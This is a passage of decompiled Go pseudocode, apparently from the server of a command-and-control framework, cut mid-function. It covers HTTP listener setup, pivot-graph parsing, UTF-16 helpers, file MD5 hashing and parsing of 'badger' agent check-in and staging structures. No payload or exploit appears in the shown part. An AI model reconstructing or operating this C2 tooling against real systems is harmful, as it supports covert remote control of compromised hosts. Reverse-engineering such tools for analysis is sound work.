        runtime.panicdottypeE(v311, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v312, "Content-Length", 14);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v389, "content-length", 14);
    }
    v313 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "request_headers", 15);
    *v313 = v359;
    if ( dword_B89DB0 != 0 )
    {
      v315 = runtime.gcWriteBarrier2();
      v314 = v389;
      *v315 = v389;
      v315[1] = v313[1];
    }
    else
    {
      v314 = v389;
    }
    v313[1] = v314;
    v316 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "request_headers", 15);
    *v316 = v359;
    if ( dword_B89DB0 != 0 )
    {
      v318 = runtime.gcWriteBarrier2();
      v317 = v389;
      *v318 = v389;
      v318[1] = v316[1];
    }
    else
    {
      v317 = v389;
    }
    v316[1] = v317;
  }
  v319 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v421, "listener", 8);
  if ( (RTYPE *)*v319 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v319, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v453 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v319[1], "response_headers", 16);
  if ( v453._1 != 0 )
  {
    v320 = *(RTYPE **)v453._0;
    v358 = v320;
    v321 = *(RTYPE **)(v453._0 + 8LL);
    v388 = v321;
    if ( v320 != nullptr )
    {
      if ( v320 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(v320, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v321, "Content-Length", 14);
      runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v388, "content-length", 14);
    }
    v322 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "response_headers", 16);
    *v322 = v358;
    if ( dword_B89DB0 != 0 )
    {
      v324 = runtime.gcWriteBarrier2();
      v323 = v388;
      *v324 = v388;
      v324[1] = v322[1];
    }
    else
    {
      v323 = v388;
    }
    v322[1] = v323;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v325 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v402, v366);
  *v325 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v327 = runtime.gcWriteBarrier2();
    v326 = v403;
    *v327 = (void *)v403;
    v327[1] = (void *)v325[1];
  }
  else
  {
    v326 = v403;
  }
  v325[1] = v326;
  v328 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v402, v366);
  *v328 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v330 = runtime.gcWriteBarrier2();
    v329 = v401;
    *v330 = (void *)v401;
    v330[1] = (void *)v328[1];
  }
  else
  {
    v329 = v401;
  }
  v328[1] = v329;
  v331 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v331 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v331);
  v435 = ($F4CF950C62AA5820B26F0A735639DC5D *)runtime.newobject(&RTYPE_$F4CF950C62AA5820B26F0A735639DC5D);
  v435->.F = (uintptr)main.br_createhttplistener.func1;
  if ( dword_B89DB0 != 0 )
  {
    v333 = runtime.gcWriteBarrier1();
    v332 = (void *)v403;
    *v333 = (void *)v403;
  }
  else
  {
    v332 = (void *)v403;
  }
  v435->.autotmp_140 = v332;
  v435->.autotmp_141.len = v366;
  if ( dword_B89DB0 != 0 )
  {
    v336 = runtime.gcWriteBarrier2();
    v334 = (uint8 *)v402;
    *v336 = (void *)v402;
    v335 = v430;
    v336[1] = v430;
  }
  else
  {
    v334 = (uint8 *)v402;
    v335 = v430;
  }
  v435->.autotmp_141.str = v334;
  v435->.autotmp_142 = v335;
  runtime.newproc(v435);
  v422 = 0;
  v423 = 0;
  v424 = 0;
  v337 = runtime.convTstring(v426, v428);
  *(_QWORD *)&v422 = &RTYPE_string;
  *((_QWORD *)&v422 + 1) = v337;
  v338 = runtime.convTstring(v408, v368);
  *(_QWORD *)&v423 = &RTYPE_string;
  *((_QWORD *)&v423 + 1) = v338;
  v339 = runtime.convTstring(v398, v363);
  *(_QWORD *)&v424 = &RTYPE_string;
  *((_QWORD *)&v424 + 1) = v339;
  v454 = fmt.Sprintf("Listener started by %s => %s:%s", 31, &v422, 3, 3);
  v382 = v454._1;
  v419 = (uint8 *)v454._0;
  v436 = (`struct { F uintptr; .autotmp_143 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_143 string }`);
  v436->.F = (uintptr)main.br_createhttplistener.func2;
  v436->.autotmp_143.len = v382;
  if ( dword_B89DB0 != 0 )
  {
    v341 = runtime.gcWriteBarrier1();
    v340 = v419;
    *v341 = v419;
  }
  else
  {
    v340 = v419;
  }
  v436->.autotmp_143.str = v340;
  runtime.newproc(v436);
  return runtime.newproc(off_8956D8);
}


/* ---- main.br_createhttplistener.func1  @ ./brute_listener_api.go:1016  ---- */


/* ---- main.br_createhttplistener.func2  @ ./brute_listener_api.go:1017  ---- */


/* ---- main.parsePivotLoop  @ ./brute_listener_api.go:1037  ---- */
// main.parsePivotLoop
__int64 __golang main.parsePivotLoop(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  __int64 v4; // rax
  unsigned __int64 v5; // rcx
  __int64 v6; // rdx
  unsigned __int64 v7; // rbx
  void *v8; // rdx
  __int64 v9; // r8
  __int64 v10; // rsi
  void **v11; // r11
  __int64 v12; // rbx
  __int64 v13; // rcx
  bool v14; // cc
  __int64 v15; // rax
  __int64 v16; // rdx
  __int64 v18; // [rsp+50h] [rbp-C0h]
  unsigned __int64 v19; // [rsp+58h] [rbp-B8h]
  __int64 v20; // [rsp+58h] [rbp-B8h]
  unsigned __int64 v21; // [rsp+60h] [rbp-B0h]
  __int64 v22; // [rsp+68h] [rbp-A8h]
  RTYPE *v23; // [rsp+70h] [rbp-A0h]
  __int64 v24; // [rsp+78h] [rbp-98h]
  void *v25; // [rsp+80h] [rbp-90h]
  __int64 v26; // [rsp+88h] [rbp-88h]
  __int64 v27; // [rsp+90h] [rbp-80h] BYREF
  __int64 v28; // [rsp+98h] [rbp-78h]
  __int64 v29; // [rsp+A0h] [rbp-70h]
  _QWORD v30[13]; // [rsp+A8h] [rbp-68h] BYREF
  __int64 v31; // [rsp+118h] [rbp+8h]
  __int64 v32; // [rsp+118h] [rbp+8h]
  __int64 v33; // [rsp+120h] [rbp+10h]
  __int64 v34; // [rsp+120h] [rbp+10h]
  __int64 v35; // [rsp+128h] [rbp+18h]
  __int64 v36; // [rsp+128h] [rbp+18h]
  __QWORD__BYTE v37; // 0:kr00_16.16
  _2__QWORDs v38; // 0:kr10_16.16

  while ( (unsigned __int64)&v27 <= *(_QWORD *)(v3 + 16) )
  {
    v32 = a1;
    v34 = a2;
    v36 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v32;
    a2 = v34;
    a3 = v36;
  }
  v35 = a3;
  v33 = a2;
  v31 = a1;
  v27 = runtime.makemap_small(a1);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  memset(v30, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B590B0, v30);
  v4 = 0;
  v5 = 0;
  v6 = 0;
  while ( v30[0] != 0 )
  {
    v7 = v6 + 1;
    v8 = *(void **)v30[0];
    v9 = *(_QWORD *)(v30[0] + 8LL);
    if ( v5 < v7 )
    {
      v25 = *(void **)v30[0];
      v18 = *(_QWORD *)(v30[0] + 8LL);
      v4 = runtime.growslice(1, &RTYPE_string);
      v8 = v25;
      v9 = v18;
    }
    v19 = v7;
    v21 = v5;
    v10 = 16 * (v7 - 1);
    *(_QWORD *)(v4 + v10 + 8) = v9;
    if ( dword_B89DB0 != 0 )
    {
      v11 = runtime.gcWriteBarrier2();
      *v11 = v8;
      v11[1] = *(void **)(v4 + v10);
    }
    v26 = v4;
    *(_QWORD *)(v4 + v10) = v8;
    runtime.mapiternext(v30);
    v4 = v26;
    v5 = v21;
    v6 = v19;
  }
  v20 = v6;
  v29 = v4;
  v12 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v12 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v12);
    v4 = v29;
    v6 = v20;
  }
  v13 = 0;
  while ( 1 )
  {
    v14 = v6 <= v13;
    if ( v6 <= v13 )
    {
      v15 = v27;
      goto LABEL_20;
    }
    v22 = v13;
    v24 = 16 * v13;
    v37 = runtime.mapaccess2_faststr(
            &`RTYPE_map[string]interface {}`,
            v31,
            *(_QWORD *)(v4 + 16 * v13),
            *(_QWORD *)(v4 + 16 * v13 + 8));
    if ( v37._1 != 0 )
      break;
    v13 = v22 + 1;
    v4 = v29;
    v6 = v20;
  }
  v28 = *(_QWORD *)(v37._0 + 8LL);
  v23 = *(RTYPE **)v37._0;
  v38 = runtime.concatstring3(0, v33, v35, *(_QWORD *)(v29 + v24), *(_QWORD *)(v29 + v24 + 8), "-<>-", 4);
  if ( v23 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(v23, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v15 = main.parsePivotLoop(v28, v38._0, v38._1);
  v14 = v20 <= v22;
LABEL_20:
  v16 = v31;
  if ( !v14 )
    return v15;
  return v16;
}


/* ---- main.parsePivotGraph  @ ./brute_listener_api.go:1062  ---- */
// main.parsePivotGraph
_3__QWORDs __golang main.parsePivotGraph(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7)
{
  __int64 v7; // r14
  __int64 i; // rdx
  _QWORD *v9; // rax
  __int64 v10; // rax
  _QWORD *v11; // rax
  __int64 v12; // rsi
  void **v13; // r11
  _QWORD *v14; // rax
  __int64 v15; // rsi
  void **v16; // r11
  _QWORD *v17; // rax
  __int64 *v18; // rax
  _QWORD *v19; // rax
  __int64 v20; // rdx
  void **v21; // r11
  __int64 v22; // rbx
  unsigned __int64 v23; // rcx
  __int64 v24; // rax
  __int64 v25; // rdx
  void **v26; // r11
  _QWORD *v27; // rax
  __int64 v28; // rdx
  void **v29; // r11
  _QWORD *v30; // rax
  __int64 v31; // rdx
  void **v32; // r11
  void **v33; // rax
  __int64 v34; // rcx
  __int64 v35; // rdx
  void **v36; // r11
  _QWORD *v37; // rax
  __int64 v38; // rdx
  void **v39; // r11
  __int64 v43; // [rsp+0h] [rbp-58h]
  unsigned __int64 v44; // [rsp+8h] [rbp-50h]
  __int64 v45; // [rsp+10h] [rbp-48h]
  __int64 v46; // [rsp+18h] [rbp-40h]
  __int64 v47; // [rsp+20h] [rbp-38h]
  __int64 v48; // [rsp+28h] [rbp-30h]
  __int64 v49; // [rsp+30h] [rbp-28h]
  __int64 v50; // [rsp+30h] [rbp-28h]
  __int64 v51; // [rsp+30h] [rbp-28h]
  __int64 v52; // [rsp+30h] [rbp-28h]
  __int64 v53; // [rsp+30h] [rbp-28h]
  __int64 v54; // [rsp+30h] [rbp-28h]
  __int64 v55; // [rsp+38h] [rbp-20h]
  _QWORD v56[3]; // [rsp+40h] [rbp-18h] BYREF
  __int64 v57; // [rsp+60h] [rbp+8h]
  __int64 v58; // [rsp+60h] [rbp+8h]
  __int64 v59; // [rsp+68h] [rbp+10h]
  __int64 v60; // [rsp+68h] [rbp+10h]
  __int64 v61; // [rsp+70h] [rbp+18h]
  __int64 v62; // [rsp+70h] [rbp+18h]
  __int64 v63; // [rsp+78h] [rbp+20h]
  __int64 v64; // [rsp+78h] [rbp+20h]
  __int64 v65; // [rsp+80h] [rbp+28h]
  __int64 v66; // [rsp+88h] [rbp+30h]
  __int64 v67; // [rsp+88h] [rbp+30h]
  __int64 v68; // [rsp+90h] [rbp+38h]
  __int64 v69; // [rsp+90h] [rbp+38h]
  __QWORD__BYTE v70; // 0:kr10_16.16
  _3__QWORDs v71; // 0:kr20_24.24
  _3__QWORDs v72; // 0:kr48_24.24
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)v56 <= *(_QWORD *)(v7 + 16) )
  {
    v58 = a1;
    v60 = a2;
    v62 = a3;
    v64 = a4;
    v65 = a5;
    v67 = a6;
    v69 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v58;
    a2 = v60;
    a3 = v62;
    a4 = v64;
    a5 = v65;
    a6 = v67;
    a7 = v69;
  }
  v63 = a4;
  v61 = a3;
  v59 = a2;
  v57 = a1;
  v68 = a7;
  v66 = a6;
  v55 = a5;
  for ( i = 0; a6 > i; i = v45 + 1 )
  {
    v45 = i;
    v56[0] = a3;
    v56[1] = a4;
    v9 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(a5 + 8 * i), "name", 4);
    if ( (RTYPE *)*v9 == &RTYPE_string && (unsigned __int8)runtime.efaceeq(*v9, v9[1], v56) != 0 )
    {
      v70 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v55 + 8 * v45), "children", 8);
      if ( v70._1 != 0 )
      {
        v17 = (_QWORD *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]interface {}`,
                          *(_QWORD *)(v55 + 8 * v45),
                          "children",
                          8);
        if ( (RTYPE *)*v17 != &`RTYPE_[]map[string]interface {}` )
          runtime.panicdottypeE(*v17, &`RTYPE_[]map[string]interface {}`, &`RTYPE_interface {}`);
        v18 = (__int64 *)v17[1];
        v44 = v18[2];
        v46 = *v18;
        v43 = v18[1];
        v48 = runtime.makemap_small(v43);
        v51 = runtime.convTstring(v57, v59);
        v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v48, "name", 4);
        *v19 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v21 = runtime.gcWriteBarrier2();
          v20 = v51;
          *v21 = (void *)v51;
          v21[1] = (void *)v19[1];
        }
        else
        {
          v20 = v51;
        }
        v19[1] = v20;
        v22 = v43 + 1;
        v23 = v44;
        if ( v44 < v43 + 1 )
          v24 = runtime.growslice(1, &`RTYPE_map[string]interface {}`);
        else
          v24 = v46;
        if ( dword_B89DB0 != 0 )
        {
          v26 = runtime.gcWriteBarrier2();
          v25 = v48;
          *v26 = (void *)v48;
          v26[1] = *(void **)(v24 + 8 * v22 - 8);
        }
        else
        {
          v25 = v48;
        }
        *(_QWORD *)(v24 + 8 * v22 - 8) = v25;
        v52 = runtime.convTslice(v24, v22, v23);
        v27 = (_QWORD *)runtime.mapassign_faststr(
                          &`RTYPE_map[string]interface {}`,
                          *(_QWORD *)(v55 + 8 * v45),
                          "children",
                          8);
        *v27 = &`RTYPE_[]map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v29 = runtime.gcWriteBarrier2();
          v28 = v52;
          *v29 = (void *)v52;
          v29[1] = (void *)v27[1];
        }
        else
        {
          v28 = v52;
        }
        v27[1] = v28;
      }
      else
      {
        v47 = runtime.makemap_small(v70._0);
        v53 = runtime.convTstring(v57, v59);
        v30 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v47, "name", 4);
        *v30 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v32 = runtime.gcWriteBarrier2();
          v31 = v53;
          *v32 = (void *)v53;
          v32[1] = (void *)v30[1];
        }
        else
        {
          v31 = v53;
        }
        v30[1] = v31;
        v33 = (void **)runtime.growslice(1, &`RTYPE_map[string]interface {}`);
        if ( dword_B89DB0 != 0 )
        {
          v36 = runtime.gcWriteBarrier2();
          v35 = v47;
          *v36 = (void *)v47;
          v36[1] = *v33;
        }
        else
        {
          v35 = v47;
        }
        *v33 = (void *)v35;
        v54 = runtime.convTslice(v33, 1, v34);
        v37 = (_QWORD *)runtime.mapassign_faststr(
                          &`RTYPE_map[string]interface {}`,
                          *(_QWORD *)(v55 + 8 * v45),
                          "children",
                          8);
        *v37 = &`RTYPE_[]map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v39 = runtime.gcWriteBarrier2();
          v38 = v54;
          *v39 = (void *)v54;
          v39[1] = (void *)v37[1];
        }
        else
        {
          v38 = v54;
        }
        v37[1] = v38;
      }
      a5 = v55;
      a6 = v66;
      a7 = v68;
      break;
    }
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v55 + 8 * v45), "children", 8)._1 != 0 )
    {
      v10 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v55 + 8 * v45), "children", 8);
      if ( *(RTYPE **)v10 != &`RTYPE_[]map[string]interface {}` )
        runtime.panicdottypeE(*(_QWORD *)v10, &`RTYPE_[]map[string]interface {}`, &`RTYPE_interface {}`);
      v72 = main.parsePivotGraph(
              v57,
              v59,
              v61,
              v63,
              **(_QWORD **)(v10 + 8),
              *(_QWORD *)(*(_QWORD *)(v10 + 8) + 8LL),
              *(_QWORD *)(*(_QWORD *)(v10 + 8) + 16LL));
      v49 = runtime.convTslice(v72._0, v72._1, v72._2);
      v11 = (_QWORD *)runtime.mapassign_faststr(
                        &`RTYPE_map[string]interface {}`,
                        *(_QWORD *)(v55 + 8 * v45),
                        "children",
                        8);
      *v11 = &`RTYPE_[]map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v13 = runtime.gcWriteBarrier2();
        v12 = v49;
        *v13 = (void *)v49;
        v13[1] = (void *)v11[1];
      }
      else
      {
        v12 = v49;
      }
      v11[1] = v12;
    }
    else
    {
      v71 = main.parsePivotGraph(v57, v59, v61, v63, 0, 0, 0);
      v50 = runtime.convTslice(v71._0, v71._1, v71._2);
      v14 = (_QWORD *)runtime.mapassign_faststr(
                        &`RTYPE_map[string]interface {}`,
                        *(_QWORD *)(v55 + 8 * v45),
                        "children",
                        8);
      *v14 = &`RTYPE_[]map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v16 = runtime.gcWriteBarrier2();
        v15 = v50;
        *v16 = (void *)v50;
        v16[1] = (void *)v14[1];
      }
      else
      {
        v15 = v50;
      }
      v14[1] = v15;
    }
    a3 = v61;
    a5 = v55;
    a4 = v63;
    a6 = v66;
    a7 = v68;
  }
  result._0 = a5;
  result._1 = a6;
  result._2 = a7;
  return result;
}


/* ---- main.Utf8toUtf16  @ ./brute_listener_api.go:1094  ---- */
// main.Utf8toUtf16
_3__QWORDs __golang main.Utf8toUtf16(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  `*golang.org/x/text/encoding.Encoder` v4; // rax
  char v8; // [rsp+0h] [rbp-Eh] BYREF
  `golang.org/x/text/encoding/unicode.Endianness` v9; // [rsp+1h] [rbp-Dh]
  `golang.org/x/text/encoding/unicode.Endianness` v10; // [rsp+2h] [rbp-Ch]
  char v11; // [rsp+3h] [rbp-Bh]
  `golang.org/x/text/encoding/internal/identifier.MIB` mib; // [rsp+4h] [rbp-Ah]
  _UNKNOWN *retaddr; // [rsp+Eh] [rbp+0h] BYREF
  __int64 v14; // [rsp+16h] [rbp+8h]
  __int64 v15; // [rsp+16h] [rbp+8h]
  __int64 v16; // [rsp+1Eh] [rbp+10h]
  __int64 v17; // [rsp+1Eh] [rbp+10h]
  __int64 v18; // [rsp+26h] [rbp+18h]
  __int64 v19; // [rsp+26h] [rbp+18h]
  _4__QWORDs v20; // 0:kr00_32.32
  `golang.org/x/text/encoding/unicode.utf16Encoding` v21; // 0:al.1,1:bl.1,2:cx.2
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v3 + 16) )
  {
    v15 = a1;
    v17 = a2;
    v19 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v15;
    a2 = v17;
    a3 = v19;
  }
  v18 = a3;
  v16 = a2;
  v14 = a1;
  v8 = 1;
  v9 = true;
  v21.mib = *(_WORD *)runtime.mapaccess1(
                        &`RTYPE_map[golang.org/x/text/encoding/unicode.Endianness][9]golang.org/x/text/encoding/internal/identifier.MIB`,
                        qword_B59470,
                        &v8);
  v10 = v9;
  v11 = 0;
  mib = v21.mib;
  v21.config.endianness = v9;
  v21.config.bomPolicy = 0;
  v4 = `golang.org/x/text/encoding/unicode.utf16Encoding.NewEncoder`(v21);
  v20 = `golang.org/x/text/encoding.(*Encoder).Bytes`(v4, v14, v16, v18);
  result._0 = v20._0;
  result._1 = v20._1;
  result._2 = v20._2;
  if ( v20._3 != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  return result;
}


/* ---- main.DecodeUTF16  @ ./brute_listener_api.go:1104  ---- */
// main.DecodeUTF16
_4__QWORDs __golang main.DecodeUTF16(__int64 a1, unsigned __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  unsigned __int64 v4; // rcx
  __int16 v9; // r9
  __int16 v10; // [rsp+42h] [rbp-13Eh] BYREF
  int v11; // [rsp+44h] [rbp-13Ch] BYREF
  unsigned __int64 v12; // [rsp+48h] [rbp-138h]
  _BYTE v13[256]; // [rsp+50h] [rbp-130h] BYREF
  bytes.Buffer v14; // [rsp+150h] [rbp-30h] BYREF
  __int64 v15; // [rsp+188h] [rbp+8h]
  __int64 v16; // [rsp+188h] [rbp+8h]
  unsigned __int64 v17; // [rsp+190h] [rbp+10h]
  unsigned __int64 v18; // [rsp+190h] [rbp+10h]
  __int64 v19; // [rsp+198h] [rbp+18h]
  _2__QWORDs v20; // 0:kr20_16.16
  _2__QWORDs v21; // 0:kr30_16.16
  _2__QWORDs v22; // 0:kr40_16.16
  _2__QWORDs v23; // 0:kr50_16.16
  `[]uint8` v24; // 0:rbx.8,8:rcx.8,16:rdi.8
  _4__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.8

  while ( (unsigned __int64)&v13[64] <= *(_QWORD *)(v3 + 16) )
  {
    v16 = a1;
    v18 = a2;
    v19 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v16;
    a2 = v18;
    a3 = v19;
  }
  if ( (a2 & 1) != 0 )
  {
    v21 = fmt.Errorf("invalid length/byte array", 25, 0, 0, 0);
    result._2 = v21._0;
    result._3 = v21._1;
    result._0 = 0;
    result._1 = 0;
  }
  else
  {
    v17 = a2;
    v15 = a1;
    v10 = 0;
    memset(&v14, 0, sizeof(v14));
    v11 = 0;
    v4 = 0;
    while ( (__int64)a2 > (__int64)v4 )
    {
      if ( a2 <= v4 )
        runtime.panicIndex(v4, a2, a2);
      v9 = *(unsigned __int8 *)(a1 + v4);
      if ( a2 <= v4 + 1 )
        runtime.panicIndex(v4 + 1, a2, a2);
      v12 = v4;
      v10 = v9 + (*(unsigned __int8 *)(v4 + a1 + 1) << 8);
      memset(v13, 0, sizeof(v13));
      v22 = `unicode/utf16.decode`(&v10, 1, 1, v13, 0, 64);
      if ( v22._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v23 = `unicode/utf8.EncodeRune`(&v11, 4, 4, *(unsigned int *)v22._0);
      if ( v23._0 > 4u )
        runtime.panicSliceAcap(v23._0, v23._1, v23._0);
      v24.array = (uint8 *)&v11;
      v24.len = v23._0;
      v24.cap = 4;
      `bytes.(*Buffer).Write`(&v14, v24);
      v4 = v12 + 2;
      a1 = v15;
      a2 = v17;
    }
    if ( v14.off > (unsigned __int64)v14.buf.len )
      runtime.panicSliceB(v14.off, a2);
    v20 = runtime.slicebytetostring(0, &v14.buf.array[v14.off & ((v14.off - v14.buf.cap) >> 63)], v14.buf.len - v14.off);
    result._0 = v20._0;
    result._1 = v20._1;
    result._2 = 0;
    result._3 = 0;
  }
  return result;
}


/* ---- main.get_file_md5  @ ./brute_listener_api.go:1121  ---- */
// main.get_file_md5
_3__QWORDs __golang main.get_file_md5(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  char v3; // al
  __int64 v4; // rax
  _QWORD v8[2]; // [rsp+12h] [rbp-38h] BYREF
  `[]uint8` v9; // [rsp+22h] [rbp-28h] BYREF
  void (**v10)(void); // [rsp+3Ah] [rbp-10h]
  char v11; // [rsp+42h] [rbp-8h] BYREF
  __int64 v12; // [rsp+52h] [rbp+8h]
  __int64 v13; // [rsp+5Ah] [rbp+10h]
  `crypto/md5.digest` *`p_crypto/md5.digest`; // 0:^48.8
  _2__QWORDs v15; // 0:kr00_16.16
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v17; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v11 <= *(_QWORD *)(v2 + 16) )
  {
    v12 = a1;
    v13 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v12;
    a2 = v13;
  }
  v10 = nullptr;
  memset(&v9, 0, sizeof(v9));
  v15 = os.OpenFile(a1, a2, 0, 0);
  if ( v15._1 != 0 )
  {
    v3 = 0;
  }
  else
  {
    v8[0] = main.get_file_md5.func1;
    v8[1] = v15._0;
    v10 = (void (**)(void))v8;
    `p_crypto/md5.digest` = (`crypto/md5.digest` *)runtime.newobject(&`RTYPE_crypto/md5.digest`);
    *(_QWORD *)`p_crypto/md5.digest`->s = 0xEFCDAB8967452301LL;
    *(_QWORD *)&`p_crypto/md5.digest`->s[2] = 0x1032547698BADCFELL;
    *(_OWORD *)&`p_crypto/md5.digest`->nx = 0;
    v4 = runtime.convI2I(&RTYPE_io.Writer, `go.itab.*md5.digest,*hash.Hash`);
    if ( io.copyBuffer(v4, `p_crypto/md5.digest`, `go.itab.*os.File,*io.Reader`, v15._0, 0, 0, 0)._1 == 0 )
    {
      v17.array = nullptr;
      v17.len = 0;
      v17.cap = 0;
      v9 = `crypto/md5.(*digest).Sum`(`p_crypto/md5.digest`, v17);
      (*v10)();
      result._0 = v9.array;
      result._2 = v9.cap;
      result._1 = v9.len;
      return result;
    }
    v3 = 1;
  }
  memset(&v9, 0, sizeof(v9));
  if ( (v3 & 1) != 0 )
    (*v10)();
  result._0 = v9.array;
  result._2 = v9.cap;
  result._1 = v9.len;
  return result;
}


/* ---- main.get_file_md5.func1  @ ./brute_listener_api.go:1124  ---- */


/* ---- main.parse_badger_entry  @ ./brute_listener_api.go:1135  ---- */
// main.parse_badger_entry
_8__QWORDs__QWORD_x32 __golang main.parse_badger_entry(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rdi
  __int64 v3; // rsi
  __int64 v4; // rax
  __int64 v5; // rbx
  __int64 len; // r11
  uint8 *v8; // r15
  __int64 v10; // rcx
  signed __int64 v11; // r13
  uint8 *v18; // r11
  __int64 v19; // r12
  uint8 *v20; // r15
  __int64 v21; // rcx
  signed __int64 v22; // rdx
  uint8 *v23; // r11
  __int64 v24; // r12
  uint8 *v25; // rcx
  __int64 v26; // rsi
  __int64 v27; // r8
  signed __int64 v28; // r15
  uint8 *v29; // r9
  __int64 v30; // r13
  uint8 *v31; // r11
  __int64 v32; // r12
  uint8 *v33; // r15
  __int64 v34; // rcx
  signed __int64 v35; // r13
  uint8 *v36; // r11
  __int64 v37; // r13
  __int64 v38; // rax
  __int64 v39; // rcx
  uint8 *str; // r12
  signed __int64 Field1; // r11
  __int64 v42; // [rsp+58h] [rbp-38h]
  __int64 v43; // [rsp+60h] [rbp-30h]
  _UNKNOWN *retaddr; // [rsp+90h] [rbp+0h] BYREF
  __int64 v46; // [rsp+198h] [rbp+108h]
  main.BadgerCheckinDownloadAuthStruct *p_main.BadgerCheckinDownloadAuthStruct; // 0:^68.8
  main.BadgerCheckinDataAuthStruct *p_main.BadgerCheckinDataAuthStruct; // 0:^70.8
  main.BadgerStagedAuthStruct *p_main.BadgerStagedAuthStruct; // 0:^78.8
  main.BadgerInitAuthStruct *p_main.BadgerInitAuthStruct; // 0:^80.8
  __QWORD__BYTE v51; // 0:kr50_16.16
  _3__QWORDs v52; // 0:kr00_24.24
  _8__QWORDs__QWORD_x32 result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.40,64:^98.256 BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
  {
    v46 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v46;
  }
  v43 = a1;
  memset(result._8, 0, 160);
  *(_OWORD *)&result._8[20] = 0;
  *(_OWORD *)&result._8[22] = 0;
  *(_OWORD *)&result._8[24] = 0;
  *(_OWORD *)&result._8[26] = 0;
  p_main.BadgerInitAuthStruct = (main.BadgerInitAuthStruct *)runtime.newobject(&RTYPE_main.BadgerInitAuthStruct);
  p_main.BadgerStagedAuthStruct = (main.BadgerStagedAuthStruct *)runtime.newobject(&RTYPE_main.BadgerStagedAuthStruct);
  p_main.BadgerStagedAuthStruct->Field0.str = nullptr;
  p_main.BadgerCheckinDataAuthStruct = (main.BadgerCheckinDataAuthStruct *)runtime.newobject(&RTYPE_main.BadgerCheckinDataAuthStruct);
  p_main.BadgerCheckinDataAuthStruct->Field0.str = nullptr;
  p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str = nullptr;
  p_main.BadgerCheckinDownloadAuthStruct = (main.BadgerCheckinDownloadAuthStruct *)runtime.newobject(&RTYPE_main.BadgerCheckinDownloadAuthStruct);
